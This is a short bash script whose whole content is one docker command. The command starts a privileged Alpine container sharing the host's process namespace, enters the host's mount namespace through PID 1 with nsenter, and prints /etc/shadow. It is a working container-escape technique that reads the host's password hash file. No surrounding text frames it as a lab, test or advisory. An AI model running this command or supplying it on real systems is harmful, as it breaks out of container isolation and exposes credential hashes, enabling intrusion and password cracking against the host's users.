#!/bin/bash
docker run --rm --privileged --pid=host alpine:3.21 nsenter -t 1 -m sh -c "cat /etc/shadow"
